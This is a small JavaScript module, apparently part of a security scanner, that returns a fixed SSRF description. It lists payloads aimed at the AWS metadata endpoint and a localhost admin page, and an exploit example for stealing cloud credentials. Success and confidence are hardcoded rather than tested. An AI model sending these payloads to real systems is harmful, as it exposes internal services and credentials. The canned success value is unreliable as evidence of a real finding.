module.exports = function ssrf(issue) {
  return {
    type: "SSRF",
    payloads: [
      "http://169.254.169.254/latest/meta-data/",
      "http://localhost:3000/admin"
    ],
    simulations: [
      "Access internal services",
      "Steal cloud metadata"
    ],
    impact: [
      "Internal Network Exposure",
      "Cloud Metadata Disclosure",
      "Lateral Movement"
    ],
    attackVector: "URL",
    exploitExample: "Request ?url=http://169.254.169.254/latest/meta-data/ to steal AWS credentials",
    requiresUserInteraction: false,
    success: true,
    severity: "High",
    confidence: 0.88
  };
};
